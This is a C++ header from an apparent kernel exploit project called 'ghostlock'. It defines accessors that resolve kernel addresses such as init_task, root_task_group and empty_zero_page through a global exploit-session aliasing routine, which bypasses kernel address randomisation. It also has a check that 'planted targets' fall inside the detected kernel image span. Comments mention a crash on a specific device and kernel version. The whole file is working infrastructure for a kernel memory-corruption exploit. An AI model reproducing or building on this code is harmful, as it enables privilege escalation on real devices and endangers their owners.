#ifndef GHOSTLOCK_PROFILE_ACCESSORS_HPP
#define GHOSTLOCK_PROFILE_ACCESSORS_HPP

#include <cstdint>

#include "kernel/runtime_struct_offsets.h"

namespace ghostlock::profile {
    inline uint32_t kernelsnitch_collisions() {
        return symbol_u32(
            [](const kernel_offsets &v) {
                return v.misc.kernelsnitch_collisions.value_or(0);
            },
            4);
    }

    inline uintptr_t slide_nfulnl_logger() {
        return ghostlock::session::g_exploit_session.addresses.data_alias(slide_nfulnl_logger_image());
    }

    inline uintptr_t slide_loggers_0_1() {
        return ghostlock::session::g_exploit_session.addresses.data_alias(slide_loggers_0_1_image());
    }

    inline uintptr_t slide_random_boot_id_data() {
        return ghostlock::session::g_exploit_session.addresses.data_alias(slide_random_boot_id_data_image());
    }

    inline uintptr_t slide_init_task() {
        return ghostlock::session::g_exploit_session.addresses.data_alias(slide_init_task_image());
    }

    inline uintptr_t slide_root_task_group() {
        return ghostlock::session::g_exploit_session.addresses.data_alias(slide_root_task_group_image());
    }

    inline uintptr_t slide_sysctl_bootid() {
        return ghostlock::session::g_exploit_session.addresses.data_alias(slide_sysctl_bootid_image());
    }

    /* pass4, crash #10 (marble / 5.10.236): the raw empty_zero_page() image VA
     * (KIMAGE_TEXT_BASE + offset = 0xffffffc08298e000) is unmapped — profile
     * offsets anchor at _text 0xffffffc008000000, not the compiled base. * Resolve it through the same data_alias() path as the W1 target and the
     * slide_* accessors above: the GL_KERNEL_VBASE per-boot detected image
     * base when set, otherwise the direct-map alias of the physical image. */
    inline uintptr_t empty_zero_page_alias() {
        return ghostlock::session::g_exploit_session.addresses.data_alias(empty_zero_page());
    }

    /* Detected image span in the final VA domain: data_alias() maps image
     * offsets into [base, base + 256 MB). Fail-closed validation for planted
     * targets: an unresolved base (lo below the direct-map floor) or a
     * candidate outside the span must never reach the PI walk. */
    struct image_span {
        uintptr_t lo = 0;
        uintptr_t hi = 0;

        bool contains(uintptr_t va) const noexcept {
            return lo >= ghostlock::kernel::DIRECT_MAP_BASE && va >= lo && va < hi;
        }
    };

    inline image_span detected_image_span() {
        const uintptr_t lo = ghostlock::session::g_exploit_session.addresses.data_alias(
            ghostlock::kernel::KIMAGE_TEXT_BASE);
        return {lo, lo + 0x10000000ULL};
    }
} // namespace ghostlock::profile

#endif
